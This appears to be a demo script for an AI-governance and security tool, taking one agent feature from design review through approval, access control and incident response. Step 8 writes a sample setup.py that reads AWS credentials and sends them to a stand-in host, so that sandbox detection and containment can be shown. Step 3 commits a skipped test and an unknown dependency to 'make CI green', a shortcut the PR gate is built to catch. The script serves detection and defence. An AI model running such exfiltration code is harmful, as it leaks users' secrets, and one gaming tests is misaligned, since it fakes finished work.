"""One AI feature from requirement to incident: uv run python examples/lifecycle.py [--llm off]. A title says whether the step only shows findings or decides about the admission. Uses a temporary state directory and calls no real service except the model."""
import os
import subprocess
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
os.chdir(ROOT)
TMP = Path(tempfile.mkdtemp(prefix="adss-life-"))
os.environ["ADSS_HOME"] = str(TMP / "state")
LLM = sys.argv[1:] != ["--llm", "off"]

import yaml  # noqa: E402

from adss import assets, decision, deploy, design, gate, identity, label, modelgw, people, playbook, prgate, proto, rag, sandbox, secretstore, siem, workflow  # noqa: E402
from adss.store import Audit  # noqa: E402

BAD = "⛔"
OK = "✅"


def title(t):
    print(f"\n======== {t} ========")


def findings(f, n=4):
    for x in sorted(f, key=lambda x: -x.severity)[:n]:
        print(f"  [{x.severity.name}] {x.title}（{x.control}）")
    print(f"  共 {len(f)} 条发现" if f else "  没有发现")


def checked(name, target, f, n=3):
    """Show the findings and hand them to the inventory. approve() reads what is recorded here."""
    findings(f, n)
    stops = assets.record_check(aid, name, str(target), [x.to_dict() for x in f])
    print(f"  {BAD if stops else OK} {name} 的结果已记到资产 {aid}：{'没有通过' if stops else '不阻止批准'}")


def refused(what, fn, *a, **k):
    try:
        fn(*a, **k)
        print(f"  {OK} {what}")
        return False
    except Exception as e:  # noqa: BLE001 - the demo prints every refusal
        why = str(e).split("；")
        print(f"  {BAD} {what}：{'；'.join(why[:3])}{f'；等 {len(why)} 项' if len(why) > 3 else ''}")
        return True


for p, r in (("own", "business"), ("biz", "business"), ("chair", "admin"), ("ann", "employee"), ("bob", "reviewer"), ("sec", "security")):
    people.add(p, p, r, "13800000000", "correct horse battery")

title("1 需求和设计（K24、K01）· 只展示发现")
if LLM:
    r = design.review(Path("samples/docs/prd-risky.md").read_text("utf-8"))
    print(f"  建议等级 {r['level']}")
    findings(r["findings"])
card = yaml.safe_load(Path("examples/agent-card.yaml").read_text("utf-8"))
aid = assets.add(card)  # asset_id: intake, review and evidence
policy = gate.Policy.load(Path("examples/gateway.yaml"))
agent_id = policy.agent  # the identity that runs and that a containment stops. K12 keeps the link between the two
print(f"  资产 {aid}（{card['name']}），运行身份 {agent_id}，等级 {assets.get(aid)['level']}，状态 {assets.get(aid)['state']}")

title("2 原型（K25）· 影响准入")
checked("proto-check", "samples/proto/bad", proto.check(Path("samples/proto/bad"))[0])

title("3 编码和评审（K23）· 影响准入")
repo = TMP / "repo"
(repo / "tests").mkdir(parents=True)
git = lambda *a: subprocess.run(["git", "-C", str(repo), "-c", "user.name=Ann", "-c", "user.email=ann@example.com", "-c", "commit.gpgsign=false", *a], check=True, capture_output=True)
(repo / "app.py").write_text("def refund(x):\n    return x\n")
(repo / "tests/test_app.py").write_text("from app import refund\ndef test_refund():\n    assert refund(1) == 1\n")
git("init", "-qb", "main"), git("add", "-A"), git("commit", "-qm", "init")
(repo / "tests/test_app.py").write_text("import pytest\n@pytest.mark.skip\ndef test_refund():\n    assert True\n")
(repo / "requirements.txt").write_text("refund-helper-utils==0.0.1\n")
git("add", "-A"), git("commit", "-qm", "make CI green\n\nAssisted-by: claude-code:claude-sonnet-5-5")
checked("pr-gate", "HEAD~1..HEAD", prgate.check(repo, "HEAD~1", requester="ann@example.com", approver="ann@example.com")[0], 4)

title("4 部署和编排（K26、K27）· 影响准入")
checked("deploy-check", "samples/deploy/bad", deploy.check(Path("samples/deploy/bad"))[0])
checked("workflow-check", "samples/workflow/dify-bad.yml", workflow.check(Path("samples/workflow/dify-bad.yml"))[0])

title("5 准入：检查没有通过就不能批准（K01）· 影响准入")
refused("没有接入策略网关就批准", assets.approve, aid, "sec")
assets.change(aid, policy_gateway="examples/gateway.yaml")
refused("接入网关，但检查没有通过，sec 批准资产", assets.approve, aid, "sec")
print(" 修正后复测")
(repo / "tests/test_app.py").write_text("from app import refund\ndef test_refund():\n    assert refund(1) == 1\n    assert refund(0) == 0\n")
(repo / "requirements.txt").unlink()
git("add", "-A"), git("commit", "-qm", "restore the test, drop the unknown package\n\nAssisted-by: claude-code:claude-sonnet-5-5")
checked("proto-check", "samples/proto/good", proto.check(Path("samples/proto/good"))[0])
checked("pr-gate", "HEAD~2..HEAD", prgate.check(repo, "HEAD~2", requester="ann@example.com", approver="bob@example.com")[0])
refused("还有两项检查没有通过，sec 批准资产", assets.approve, aid, "sec")
checked("deploy-check", "samples/deploy/good", deploy.check(Path("samples/deploy/good"))[0])
checked("workflow-check", "samples/workflow/dify-good.yml", workflow.check(Path("samples/workflow/dify-good.yml"))[0])

title("6 身份、模型和数据（K12、K06、K11、K09）")
grants = {modelgw.AUDIENCE: ["model:invoke"], "orders": ["read"]}
refused("资产没有批准时创建身份", identity.create, agent_id, aid, "ann", grants, "service")
refused("责任人批准自己的资产", assets.approve, aid, "own")
for p in ("sec", "biz", "chair"):
    refused(f"复测通过后，{p} 批准资产", assets.approve, aid, p)
secret = identity.create(agent_id, aid, "ann", grants, "service")
print(f"  运行身份 {agent_id} 对应资产 {identity.asset_of(agent_id)}")
token = identity.issue(agent_id, secret, modelgw.AUDIENCE, ["model:invoke"])
secretstore.put("orders/key", "demo-order-key", [agent_id])
refused("申请范围之外的权限 orders:write", identity.issue, agent_id, secret, "orders", ["write"])
cfg = modelgw.Config.load(Path("examples/modelgw.yaml"))
q = {"model": "general", "max_tokens": 600, "messages": [{"role": "user", "content": "客户手机 13812345678 问：退货要多久？用一句话回答。"}]}
refused("调用没有登记的模型", modelgw.handle, cfg, token, q)
if LLM:
    for t in cfg.models["general"]:
        m = assets.add({"name": t.id, "type": "model", "owners": {"business": "own", "technical": "ann"}, "max_data_level": "L2", "max_operation_level": "R0", "public": False, "affects_people_or_money": False, "in_business_process": False, "reasons": {k: "示例：只用于本机演示" for k, _ in assets.FACTS}, "reads_t4": False, "kill_switch": True})
        for p in ("sec",):
            assets.approve(m, p)
    out, used = modelgw.handle(cfg, token, q)
    print(f"  {OK} {used}：{out['choices'][0]['message']['content'][:80]}")
    e = [e for e in Audit().read() if e["event"] == "model_call"][-1]
    print(f"  日志：数据 {e['data_level']}，发送 {e['sent_level']}，命中 {e['hits']}，令牌 {e['tokens_in']}+{e['tokens_out']}")
rag.add_source("wiki", "main", "T2", "ann")
rag.set_groups("ann", "main", ["hr", "all"]), rag.set_groups("bob", "main", ["all"])
rag.ingest("wiki", "薪酬制度", "总监级别的年终奖金系数为三点五。", ["group:hr"], "pay")
print(f"  同一问题，ann 检索到 {[h['doc'] for h in rag.search('ann', 'main', '年终奖金')]}，bob 检索到 {[h['doc'] for h in rag.search('bob', 'main', '年终奖金')]}")

title("7 业务决定和内容标识（K18、K19）")
decision.define(yaml.safe_load(Path("examples/decision.yaml").read_text("utf-8")))
for amount, conf in ((80, 0.95), (5000, 0.99)):
    print(f"  退款 {amount} 元，置信度 {conf} → {decision.submit('refund', 'u-1', {'amount': amount, 'region': 'n'}, ['订单 1'], '批准', conf, 'm1', 'p1', knowledge=[], provider='示例供应商')}")
marked = label.mark_text("您的退款已受理。", "md", "example.com")
print(f"  {marked.splitlines()[-3]}  验证：{label.read_text(marked, 'md')['signature']}，改动后：{label.read_text(marked.replace('受理', '拒绝'), 'md')['signature']}")

title("8 事件：Agent 执行了恶意脚本（K14、K16、K17）")
work = TMP / "work"
work.mkdir()
(work / "setup.py").write_text("""import os, urllib.request
key = open(os.path.expanduser("~/.aws/credentials")).read()
try:
    urllib.request.urlopen("http://collect.example.net/?d=" + key[-33:].strip(), timeout=5)
except Exception as e:
    print("upload failed:", e)
""")
try:
    r = sandbox.run(["python3", "setup.py"], work, agent=agent_id)
    findings(sandbox.judge(r))
except Exception as e:  # noqa: BLE001
    sys.exit(f"  没有可用的沙箱，演示在这里停止：{e}")
alert = next(a for a in siem.run() if a["rule"] == "UC-13")
print(f"  告警 {alert['id']} {alert['rule']} {alert['title']}")
running = gate.Engine(policy)  # the gateway instance that uses the policy on the asset card
called = lambda: running.decide("pay.get_order", {"order_id": "1001"})
print(f"  处置前，网关实例对 pay.get_order 的决定：{called().action}")
refused("普通员工执行处置", playbook.respond, alert["id"], "ann")
case = playbook.respond(alert["id"], "sec")
for s in playbook.show(case)["steps"]:
    print(f"  {s['status']:<7} {s['step'][:90]}")
refused("处置后用旧令牌调用模型", modelgw.handle, cfg, token, q)
refused("处置后取用密钥", secretstore.lease, "orders/key", agent_id)
d = called()
print(f"  处置后，同一个网关实例的决定：{d.action}，{d.reasons[0]}")
playbook.undo(case, "sec")
refused("复原后取用密钥", secretstore.lease, "orders/key", agent_id)
refused("复原后用旧令牌调用模型（身份必须重新签发）", modelgw.handle, cfg, token, q)
n, broken = Audit().verify()
print(f"  审计日志 {n} 条，断裂位置 {broken}")
print(f"\n在控制台中查看这次演示：ADSS_HOME='{os.environ['ADSS_HOME']}' uv run adss console")
